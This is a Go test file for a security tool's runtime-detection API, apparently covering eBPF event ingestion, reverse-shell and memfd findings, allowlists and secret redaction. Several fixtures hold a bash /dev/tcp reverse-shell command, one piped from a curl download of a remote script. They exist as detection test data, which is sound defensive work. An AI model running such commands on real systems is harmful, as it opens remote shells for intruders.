package api_test

import (
	"crypto/rand"
	"database/sql"
	"encoding/json"
	"net/http"
	"reflect"
	"sort"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	_ "modernc.org/sqlite"

	"github.com/lilfrogdev/vulnfrog/internal/api"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func runtimeEventsBody(t *testing.T, events []models.RuntimeEvent) []byte {
	t.Helper()
	raw, err := json.Marshal(map[string]any{"events": events})
	if err != nil {
		t.Fatalf("marshal runtime events: %v", err)
	}
	return raw
}

func runtimeReverseShellEvent() models.RuntimeEvent {
	return models.RuntimeEvent{
		Kind:     models.RuntimeKindExec,
		Severity: models.SeverityInfo,
		PID:      4242,
		PPID:     1,
		UID:      0,
		Comm:     "bash",
		Args:     "-i >& /dev/tcp/203.0.113.50/4444 0>&1",
	}
}

func runtimeBenignEvent() models.RuntimeEvent {
	return models.RuntimeEvent{
		Timestamp: time.Now().UTC(),
		Kind:      models.RuntimeKindExec,
		PID:       100,
		PPID:      1,
		UID:       1000,
		Comm:      "ls",
		Args:      "-la /tmp",
	}
}

func TestRuntimeAgentIngestAndFindings(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	hostID, agentToken := env.enrollHost()

	spoofed := runtimeReverseShellEvent()
	spoofed.WorkspaceID = "ws_spoofed"
	spoofed.HostID = "hst_spoofed"
	spoofed.Hostname = "spoofed-host"
	events := []models.RuntimeEvent{spoofed, runtimeBenignEvent()}

	var ingest struct {
		Accepted        int `json:"accepted"`
		FindingsCreated int `json:"findings_created"`
	}
	resp, raw := env.postCompressed(t, "/api/v1/agent/runtime", runtimeEventsBody(t, events), agentToken)
	requireStatus(t, resp, http.StatusOK)
	if err := json.Unmarshal(raw, &ingest); err != nil {
		t.Fatalf("decode ingest response: %v: %s", err, raw)
	}
	if ingest.Accepted != 2 || ingest.FindingsCreated != 1 {
		t.Fatalf("unexpected ingest response: %+v", ingest)
	}

	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{"events": []models.RuntimeEvent{}}, agentToken, &ingest)
	requireStatus(t, resp, http.StatusOK)
	if ingest.Accepted != 0 || ingest.FindingsCreated != 0 {
		t.Fatalf("empty batch was not a no-op: %+v", ingest)
	}

	// Raw runtime telemetry belongs only in the log store, scoped to the authenticated host.
	var logs models.LogQueryResult
	resp = env.request(http.MethodGet, "/api/v1/logs?source=ebpf", nil, "", &logs)
	requireStatus(t, resp, http.StatusOK)
	if logs.Total != 2 || len(logs.Events) != 2 {
		t.Fatalf("unexpected runtime log count: total=%d events=%d", logs.Total, len(logs.Events))
	}
	var matchedLog *models.SecurityLogEvent
	for i := range logs.Events {
		event := &logs.Events[i]
		if event.Source != "ebpf" {
			t.Fatalf("runtime event source = %q, want ebpf", event.Source)
		}
		if event.WorkspaceID != models.DefaultWorkspaceID || event.HostID != hostID || event.Hostname != "prod-1" {
			t.Fatalf("runtime event was not scoped to the authenticated host: %+v", event)
		}
		if event.Fields["rule_id"] == ebpf.RuleReverseShell {
			matchedLog = event
		}
	}
	if matchedLog == nil {
		t.Fatalf("reverse shell detection missing from log store: %+v", logs.Events)
	}
	if matchedLog.Fields["mitre_technique"] != "T1059.004" {
		t.Fatalf("matched log missing MITRE enrichment: %+v", matchedLog.Fields)
	}

	var findingsResp struct {
		Findings []models.Finding `json:"findings"`
	}
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &findingsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(findingsResp.Findings) != 1 {
		t.Fatalf("expected one runtime finding, got %+v", findingsResp.Findings)
	}
	finding := findingsResp.Findings[0]
	if finding.RuleID != ebpf.RuleReverseShell || finding.Severity != models.SeverityCritical || finding.HostID != hostID {
		t.Fatalf("unexpected runtime finding: %+v", finding)
	}
	if finding.Category != models.CategoryRuntime || finding.Hostname != "prod-1" {
		t.Fatalf("runtime finding not scoped: %+v", finding)
	}
	if want := []string{"SI-4", "SC-7"}; !reflect.DeepEqual(finding.Controls, want) {
		t.Fatalf("runtime finding controls = %v, want %v", finding.Controls, want)
	}
	if finding.Fingerprint == "" || finding.Service != "bash" || finding.Evidence["comm"] != "bash" {
		t.Fatalf("unexpected runtime finding details: %+v", finding)
	}

	var detail api.HostDetailResponse
	resp = env.request(http.MethodGet, "/api/v1/hosts/"+hostID, nil, "", &detail)
	requireStatus(t, resp, http.StatusOK)
	if detail.Host.FindingCounts.Critical < 1 || detail.Host.PostureScore >= 100 {
		t.Fatalf("host posture was not recalculated: %+v", detail.Host)
	}

	// No raw runtime event tables may exist in SQLite.
	db, err := sql.Open("sqlite", env.dbPath)
	if err != nil {
		t.Fatalf("open sqlite for inspection: %v", err)
	}
	defer db.Close()
	rows, err := db.Query(`SELECT name FROM sqlite_master WHERE type = 'table'`)
	if err != nil {
		t.Fatalf("list sqlite tables: %v", err)
	}
	defer rows.Close()
	var tables []string
	for rows.Next() {
		var name string
		if err := rows.Scan(&name); err != nil {
			t.Fatalf("scan sqlite table name: %v", err)
		}
		if strings.HasPrefix(name, "sqlite_stat") {
			continue
		}
		tables = append(tables, name)
	}
	if err := rows.Err(); err != nil {
		t.Fatalf("iterate sqlite tables: %v", err)
	}
	sort.Strings(tables)
	wantTables := []string{
		"agent_wakeups", "alert_channels", "alert_events", "analysis_jobs", "api_keys", "auth_sessions",
		"case_changes", "case_findings", "case_proofs", "cases",
		"chatops_integrations", "chatops_replay_cache", "chatops_user_links",
		"delivery_outbox", "drift_events", "enrollment_tokens",
		"findings", "governance_chain", "governance_chain_dead_letters", "governance_chain_meta", "host_pairings", "host_snapshot_projections", "host_tags", "hosts",
		"inventory_containers", "inventory_packages", "inventory_services",
		"maintenance_windows",
		"mcp_signal_heads", "mcp_signals",
		"oauth_auth_codes", "oauth_clients", "oauth_device_codes", "oauth_tokens",
		"policies", "posture_history", "risk_acceptance_coverages", "risk_acceptances",
		"saml_assertion_replays", "saml_authn_requests", "saml_identities", "saml_providers",
		"schema_migrations", "scim_group_members", "scim_groups", "scim_tokens", "scim_users", "scim_workspace_denials",
		"siem_export_sinks", "snapshot_evidence_meta", "snapshot_inventory_blocks", "snapshots", "suppressions",
		"ticket_integrations", "ticket_links",
		"users", "wakeup_events", "workspace_invites", "workspace_members", "workspace_roles", "workspaces",
	}
	if !reflect.DeepEqual(tables, wantTables) {
		t.Fatalf("sqlite tables = %v, want %v", tables, wantTables)
	}

	// A later snapshot must not resolve runtime findings.
	resp = env.request(http.MethodPost, "/api/v1/ingest/snapshot", map[string]any{"facts": testSnapshotFacts()}, agentToken, nil)
	requireStatus(t, resp, http.StatusOK)
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &findingsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(findingsResp.Findings) != 1 {
		t.Fatalf("runtime finding was not preserved across snapshot ingest: %+v", findingsResp.Findings)
	}
}

func TestRuntimeAuthAndLimits(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	_, agentToken := env.enrollHost()

	payload := map[string]any{"events": []models.RuntimeEvent{runtimeBenignEvent()}}

	// A browser session is not agent authentication.
	resp := env.request(http.MethodPost, "/api/v1/agent/runtime", payload, "", nil)
	requireStatus(t, resp, http.StatusUnauthorized)
	resp, _ = env.rawRequestWithClient(&http.Client{}, http.MethodPost, "/api/v1/agent/runtime", payload, "")
	requireStatus(t, resp, http.StatusUnauthorized)

	// Agent tokens cannot read runtime telemetry.
	resp, _ = env.rawRequestWithClient(&http.Client{}, http.MethodGet, "/api/v1/runtime/summary", nil, agentToken)
	requireStatus(t, resp, http.StatusUnauthorized)
	resp, _ = env.rawRequestWithClient(&http.Client{}, http.MethodGet, "/api/v1/runtime/events", nil, agentToken)
	requireStatus(t, resp, http.StatusUnauthorized)

	tooMany := make([]models.RuntimeEvent, 501)
	for i := range tooMany {
		tooMany[i] = runtimeBenignEvent()
	}
	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{"events": tooMany}, agentToken, nil)
	requireStatus(t, resp, http.StatusBadRequest)

	bomb := []models.RuntimeEvent{{Kind: models.RuntimeKindExec, Comm: "x", Args: strings.Repeat("a", 2<<20)}}
	resp, _ = env.postCompressed(t, "/api/v1/agent/runtime", runtimeEventsBody(t, bomb), agentToken)
	requireStatus(t, resp, http.StatusRequestEntityTooLarge)

	resp = env.request(http.MethodGet, "/api/v1/runtime/events?limit=0", nil, "", nil)
	requireStatus(t, resp, http.StatusBadRequest)
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?since=nope", nil, "", nil)
	requireStatus(t, resp, http.StatusBadRequest)
}

func TestRuntimeUnmatchedEventCannotSpoofDetection(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	_, agentToken := env.enrollHost()

	spoofed := models.RuntimeEvent{
		Kind:           models.RuntimeKindExec,
		Severity:       models.SeverityCritical,
		RuleID:         ebpf.RuleReverseShell,
		RuleTitle:      "Interactive reverse shell detected",
		MITRETechnique: "T1059.004",
		PID:            100,
		UID:            1000,
		Comm:           "ls",
		Args:           "-la /tmp",
	}
	resp := env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{
		"events": []models.RuntimeEvent{spoofed},
	}, agentToken, nil)
	requireStatus(t, resp, http.StatusOK)

	var logs models.LogQueryResult
	resp = env.request(http.MethodGet, "/api/v1/logs?source=ebpf", nil, "", &logs)
	requireStatus(t, resp, http.StatusOK)
	if logs.Total != 1 || len(logs.Events) != 1 {
		t.Fatalf("unexpected runtime log count: total=%d events=%d", logs.Total, len(logs.Events))
	}
	logged := logs.Events[0]
	if logged.Severity != models.SeverityInfo {
		t.Fatalf("spoofed event severity = %q, want info", logged.Severity)
	}
	for _, key := range []string{"rule_id", "rule_title", "mitre_technique"} {
		if value := logged.Fields[key]; value != "" {
			t.Fatalf("spoofed %s was not cleared: %q", key, value)
		}
	}

	var findingsResp struct {
		Findings []models.Finding `json:"findings"`
	}
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime", nil, "", &findingsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(findingsResp.Findings) != 0 {
		t.Fatalf("spoofed event created findings: %+v", findingsResp.Findings)
	}

	var summary models.RuntimeSummaryResponse
	resp = env.request(http.MethodGet, "/api/v1/runtime/summary", nil, "", &summary)
	requireStatus(t, resp, http.StatusOK)
	if summary.SeverityCounts.Info != 0 {
		t.Fatalf("unmatched info telemetry counted as detection: %+v", summary.SeverityCounts)
	}
}

func TestRuntimeLongArgsDetectedBeforeTruncation(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	_, agentToken := env.enrollHost()

	args := strings.Repeat("a", 2047) + "€ bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"
	event := models.RuntimeEvent{
		Kind: models.RuntimeKindExec,
		PID:  4242,
		UID:  0,
		Comm: "bash",
		Exe:  "/usr/bin/bash",
		Args: args,
	}
	resp := env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{
		"events": []models.RuntimeEvent{event},
	}, agentToken, nil)
	requireStatus(t, resp, http.StatusOK)

	var findingsResp struct {
		Findings []models.Finding `json:"findings"`
	}
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &findingsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(findingsResp.Findings) != 1 || findingsResp.Findings[0].RuleID != ebpf.RuleReverseShell {
		t.Fatalf("indicator beyond 2048 bytes was not detected: %+v", findingsResp.Findings)
	}

	var logs models.LogQueryResult
	resp = env.request(http.MethodGet, "/api/v1/logs?source=ebpf", nil, "", &logs)
	requireStatus(t, resp, http.StatusOK)
	if len(logs.Events) != 1 {
		t.Fatalf("runtime log count = %d, want 1", len(logs.Events))
	}
	stored := logs.Events[0].Fields["args"]
	if len(stored) > 2048 || !utf8.ValidString(stored) {
		t.Fatalf("stored args len=%d valid=%v, want <=2048 valid UTF-8", len(stored), utf8.ValidString(stored))
	}
}

func TestRuntimeCompressedBodyOverLimit(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	_, agentToken := env.enrollHost()

	incompressible := make([]byte, (1<<20)+4096)
	if _, err := rand.Read(incompressible); err != nil {
		t.Fatalf("generate incompressible body: %v", err)
	}
	resp, _ := env.postCompressed(t, "/api/v1/agent/runtime", incompressible, agentToken)
	requireStatus(t, resp, http.StatusRequestEntityTooLarge)
}

func TestRuntimeSummaryEventsAndCarryForward(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	hostID, agentToken := env.enrollHost()

	facts := testSnapshotFacts()
	facts.RuntimeSensor = &models.RuntimeSensorStatus{
		Enabled:        true,
		Active:         true,
		Mode:           models.RuntimeModeCoreEBPF,
		KernelVersion:  "6.8",
		BTFAvailable:   true,
		ProbesAttached: []string{"sys_enter_execve", "sys_enter_connect"},
		EventsCaptured: 10,
	}
	resp := env.request(http.MethodPost, "/api/v1/ingest/snapshot", map[string]any{
		"facts":         facts,
		"snapshot_mode": models.SnapshotModeFull,
	}, agentToken, nil)
	requireStatus(t, resp, http.StatusOK)

	events := []models.RuntimeEvent{
		runtimeReverseShellEvent(),
		runtimeBenignEvent(),
		{Kind: models.RuntimeKindNetConnect, Comm: "curl", DestIP: "203.0.113.9", DestPort: 443},
	}
	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{"events": events}, agentToken, nil)
	requireStatus(t, resp, http.StatusOK)

	var summary models.RuntimeSummaryResponse
	resp = env.request(http.MethodGet, "/api/v1/runtime/summary", nil, "", &summary)
	requireStatus(t, resp, http.StatusOK)
	if summary.TotalHosts != 1 || summary.ActiveSensors != 1 || summary.LogDriver != "parquet" {
		t.Fatalf("unexpected runtime summary: %+v", summary)
	}
	if summary.TotalEvents != 3 || summary.SeverityCounts.Critical < 1 {
		t.Fatalf("unexpected runtime summary counts: %+v", summary)
	}
	if len(summary.Hosts) != 1 || summary.Hosts[0].HostID != hostID || summary.Hosts[0].OpenDetections != 1 {
		t.Fatalf("unexpected runtime host summary: %+v", summary.Hosts)
	}
	host := summary.Hosts[0]
	if !host.Sensor.Active || host.Sensor.Mode != models.RuntimeModeCoreEBPF || len(host.Sensor.ProbesAttached) != 2 {
		t.Fatalf("unexpected host sensor status: %+v", host.Sensor)
	}
	if len(summary.MITREBreakdown) == 0 || summary.MITREBreakdown[0].Technique != "T1059.004" {
		t.Fatalf("unexpected MITRE breakdown: %+v", summary.MITREBreakdown)
	}
	if len(summary.RecentDetections) == 0 || summary.RecentDetections[0].RuleID != ebpf.RuleReverseShell {
		t.Fatalf("unexpected recent detections: %+v", summary.RecentDetections)
	}

	var list models.RuntimeEventsResponse
	resp = env.request(http.MethodGet, "/api/v1/runtime/events", nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 3 || len(list.Events) != 3 || list.Stats.Driver != "parquet" {
		t.Fatalf("unexpected runtime event list: %+v", list)
	}

	resp = env.request(http.MethodGet, "/api/v1/runtime/events?host_id="+hostID, nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 3 {
		t.Fatalf("host filter matched %d events, want 3", list.Total)
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?host_id=hst_other", nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 0 || list.Events == nil {
		t.Fatalf("missing host filter leaked events: %+v", list)
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?kind=net_connect", nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 1 || list.Events[0].Kind != models.RuntimeKindNetConnect {
		t.Fatalf("kind filter leaked: %+v", list.Events)
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?severity=critical", nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 1 || list.Events[0].RuleID != ebpf.RuleReverseShell {
		t.Fatalf("severity filter leaked: %+v", list.Events)
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?rule_id="+ebpf.RuleReverseShell, nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 1 || len(list.Events) != 1 || list.Events[0].RuleID != ebpf.RuleReverseShell {
		t.Fatalf("rule filter leaked: %+v", list.Events)
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?q=bash", nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 1 || list.Events[0].Comm != "bash" {
		t.Fatalf("q filter leaked: %+v", list.Events)
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/events?since=1h&limit=1", nil, "", &list)
	requireStatus(t, resp, http.StatusOK)
	if list.Total != 3 || len(list.Events) != 1 {
		t.Fatalf("since/limit filter unexpected: total=%d events=%d", list.Total, len(list.Events))
	}
	resp = env.request(http.MethodGet, "/api/v1/runtime/summary?host_id=hst_other", nil, "", &summary)
	requireStatus(t, resp, http.StatusOK)
	if summary.TotalHosts != 0 || summary.TotalEvents != 0 {
		t.Fatalf("summary host filter leaked: %+v", summary)
	}

	// A fast snapshot that omits the sensor must carry the previous status forward.
	fast := testSnapshotFacts()
	fast.RuntimeSensor = nil
	resp = env.request(http.MethodPost, "/api/v1/ingest/snapshot", map[string]any{
		"facts":         fast,
		"snapshot_mode": models.SnapshotModeFast,
	}, agentToken, nil)
	requireStatus(t, resp, http.StatusOK)

	var detail api.HostDetailResponse
	resp = env.request(http.MethodGet, "/api/v1/hosts/"+hostID, nil, "", &detail)
	requireStatus(t, resp, http.StatusOK)
	carried := detail.LatestSnapshot.Facts.RuntimeSensor
	if carried == nil || !carried.Active || carried.Mode != models.RuntimeModeCoreEBPF {
		t.Fatalf("runtime sensor was not carried forward: %+v", carried)
	}
	if len(carried.ProbesAttached) != 2 {
		t.Fatalf("carried probes = %v", carried.ProbesAttached)
	}

	resp = env.request(http.MethodGet, "/api/v1/runtime/summary", nil, "", &summary)
	requireStatus(t, resp, http.StatusOK)
	if summary.ActiveSensors != 1 || len(summary.Hosts) != 1 || !summary.Hosts[0].Sensor.Active {
		t.Fatalf("carried sensor missing from summary: %+v", summary)
	}
}

func TestRuntimeAllowlistSuppressesMatchingEvents(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	hostID, agentToken := env.enrollHost()

	var policyResp struct {
		Policy models.Policy `json:"policy"`
	}
	resp := env.request(http.MethodPut, "/api/v1/policy", map[string]any{
		"runtime_allowlist": []string{" /dev/shm/hstgr. ", "", "/dev/shm/hstgr."},
	}, "", &policyResp)
	requireStatus(t, resp, http.StatusOK)
	if want := []string{"/dev/shm/hstgr."}; !reflect.DeepEqual(policyResp.Policy.RuntimeAllowlist, want) {
		t.Fatalf("runtime allowlist = %v, want %v", policyResp.Policy.RuntimeAllowlist, want)
	}

	events := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, PID: 501, UID: 0, Comm: "hstgr", Exe: "/dev/shm/hstgr.agent"},
		{Kind: models.RuntimeKindExec, PID: 502, UID: 0, Comm: "evil", Exe: "/dev/shm/evil"},
	}
	var ingest struct {
		Accepted        int `json:"accepted"`
		FindingsCreated int `json:"findings_created"`
	}
	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{"events": events}, agentToken, &ingest)
	requireStatus(t, resp, http.StatusOK)
	if ingest.Accepted != 2 || ingest.FindingsCreated != 1 {
		t.Fatalf("unexpected ingest response: %+v", ingest)
	}

	var findingsResp struct {
		Findings []models.Finding `json:"findings"`
	}
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &findingsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(findingsResp.Findings) != 1 {
		t.Fatalf("expected only the non-allowlisted event to create a finding: %+v", findingsResp.Findings)
	}
	finding := findingsResp.Findings[0]
	if finding.RuleID != ebpf.RuleMemfdExec || finding.HostID != hostID {
		t.Fatalf("unexpected finding: %+v", finding)
	}
	if finding.Evidence["exe"] != "/dev/shm/evil" {
		t.Fatalf("finding came from the allowlisted event: %+v", finding.Evidence)
	}
}

func TestRuntimeIngestRedactsSecretsAfterDetection(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	_, agentToken := env.enrollHost()

	event := models.RuntimeEvent{
		Kind: models.RuntimeKindExec,
		PID:  4242,
		UID:  0,
		Comm: "bash",
		Args: `curl -s --password supersecret https://example.test/p.sh | bash -i >& /dev/tcp/203.0.113.50/4444 0>&1 -H 'Authorization: Bearer vf_secret999'`,
	}
	var ingest struct {
		Accepted        int `json:"accepted"`
		FindingsCreated int `json:"findings_created"`
	}
	resp := env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{
		"events": []models.RuntimeEvent{event},
	}, agentToken, &ingest)
	requireStatus(t, resp, http.StatusOK)
	if ingest.FindingsCreated < 1 {
		t.Fatalf("detection did not fire on secret-bearing event: %+v", ingest)
	}

	var findingsResp struct {
		Findings []models.Finding `json:"findings"`
	}
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &findingsResp)
	requireStatus(t, resp, http.StatusOK)
	if len(findingsResp.Findings) == 0 {
		t.Fatal("expected a persisted runtime finding")
	}

	var logs models.LogQueryResult
	resp = env.request(http.MethodGet, "/api/v1/logs?source=ebpf", nil, "", &logs)
	requireStatus(t, resp, http.StatusOK)
	if logs.Total == 0 {
		t.Fatal("expected a persisted runtime log event")
	}

	var persisted strings.Builder
	for _, finding := range findingsResp.Findings {
		evidence, err := json.Marshal(finding.Evidence)
		if err != nil {
			t.Fatalf("marshal finding evidence: %v", err)
		}
		persisted.WriteString(finding.Description)
		persisted.Write(evidence)
	}
	for _, logEvent := range logs.Events {
		fields, err := json.Marshal(logEvent.Fields)
		if err != nil {
			t.Fatalf("marshal log fields: %v", err)
		}
		persisted.WriteString(logEvent.Message)
		persisted.Write(fields)
	}
	text := persisted.String()
	for _, secret := range []string{"supersecret", "vf_secret999"} {
		if strings.Contains(text, secret) {
			t.Fatalf("persisted runtime data leaked %q: %s", secret, text)
		}
	}
	if !strings.Contains(text, "[REDACTED]") {
		t.Fatalf("persisted runtime data was not redacted: %s", text)
	}
}

func TestRuntimeAllowlistPathGlob(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	hostID, agentToken := env.enrollHost()

	for _, bad := range []string{"*", "/dev/shm/*", "runtime-memfd-exec:/dev/shm/*"} {
		resp := env.request(http.MethodPut, "/api/v1/policy", map[string]any{
			"runtime_allowlist": []string{bad},
		}, "", nil)
		if resp.StatusCode != http.StatusBadRequest {
			t.Fatalf("allowlist %q: status = %d, want 400", bad, resp.StatusCode)
		}
	}

	var policyResp struct {
		Policy models.Policy `json:"policy"`
	}
	resp := env.request(http.MethodPut, "/api/v1/policy", map[string]any{
		"runtime_allowlist": []string{"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
	}, "", &policyResp)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("valid glob allowlist rejected: status %d", resp.StatusCode)
	}

	events := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, PID: 601, UID: 0, Comm: "f", Exe: "/dev/shm/hstgr.ab12/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, PID: 602, UID: 0, Comm: "evil", Exe: "/dev/shm/evil"},
	}
	var ingest struct {
		Accepted        int `json:"accepted"`
		FindingsCreated int `json:"findings_created"`
	}
	resp = env.request(http.MethodPost, "/api/v1/agent/runtime", map[string]any{"events": events}, agentToken, &ingest)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("ingest status = %d", resp.StatusCode)
	}
	if ingest.Accepted != 2 || ingest.FindingsCreated != 1 {
		t.Fatalf("unexpected ingest response: %+v", ingest)
	}

	var findingsResp struct {
		Findings []models.Finding `json:"findings"`
	}
	resp = env.request(http.MethodGet, "/api/v1/findings?category=runtime&status=open", nil, "", &findingsResp)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("findings status = %d", resp.StatusCode)
	}
	if len(findingsResp.Findings) != 1 {
		t.Fatalf("expected only non-allowlisted event to create a finding: %+v", findingsResp.Findings)
	}
	finding := findingsResp.Findings[0]
	if finding.RuleID != ebpf.RuleMemfdExec || finding.Severity != models.SeverityCritical || finding.HostID != hostID {
		t.Fatalf("unexpected finding: %+v", finding)
	}
	if finding.Evidence["exe"] != "/dev/shm/evil" {
		t.Fatalf("finding came from the allowlisted event: %+v", finding.Evidence)
	}
}

func TestRuntimeAllowlistBracketedIPv6(t *testing.T) {
	t.Parallel()
	env := newLogTestEnv(t)
	env.setupAdmin()
	want := []string{"[2001:db8::1]:443", "runtime-suspicious-outbound:[2001:db8::1]:443"}
	var policyResp struct {
		Policy models.Policy `json:"policy"`
	}
	resp := env.request(http.MethodPut, "/api/v1/policy", map[string]any{
		"runtime_allowlist": want,
	}, "", &policyResp)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("bracketed IPv6 allowlist rejected: status %d", resp.StatusCode)
	}
	if !reflect.DeepEqual(policyResp.Policy.RuntimeAllowlist, want) {
		t.Fatalf("runtime allowlist = %v, want %v", policyResp.Policy.RuntimeAllowlist, want)
	}
}
